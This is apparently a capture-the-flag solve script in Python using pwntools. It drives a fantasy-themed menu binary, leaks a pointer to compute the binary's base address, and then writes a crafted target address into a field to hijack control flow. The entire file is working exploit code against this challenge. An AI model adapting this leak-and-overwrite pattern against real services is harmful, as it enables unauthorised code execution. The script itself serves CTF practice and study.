import re
import sys
from pwn import *

elixir = 0x3a70
rite = 0x38d2

context.log_level = "error"

if len(sys.argv) == 3:
    io = remote(sys.argv[1], int(sys.argv[2]))
elif len(sys.argv) == 2:
    io = process([sys.argv[1]])
else:
    print("usage: solve.py HOST PORT   OR   solve.py ./binary")
    sys.exit(1)

io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"Relic name to etch: ", b"Minor Elixir")
io.sendlineafter(b"Satchel echo index to mirror (0-7): ", b"0")
io.sendlineafter(b"Binding sigil as hex address: ", b"0")

io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"> ", b"2")

io.sendlineafter(b"> ", b"4")
listing = io.recvuntil(b"\n1. Prepare a relic for the next bulk binding", timeout=3)
leaked = int(re.search(rb"Minor Elixir\s*/ sigil 0x([0-9a-fA-F]+)", listing).group(1), 16)

base = leaked - elixir
target = base + rite

io.sendlineafter(b"> ", b"3")

io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"3")

for _ in range(7):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"> ", b"1")

io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"Relic name to etch: ", b"Black Crown")
io.sendlineafter(b"Satchel echo index to mirror (0-7): ", b"0")
io.sendlineafter(b"Binding sigil as hex address: ", hex(target).encode())

io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"Relic index: ", b"0")

io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"4")

data = io.recvuntil(b"================== Main Omen ==================", timeout=5)
print(data)

io.close()
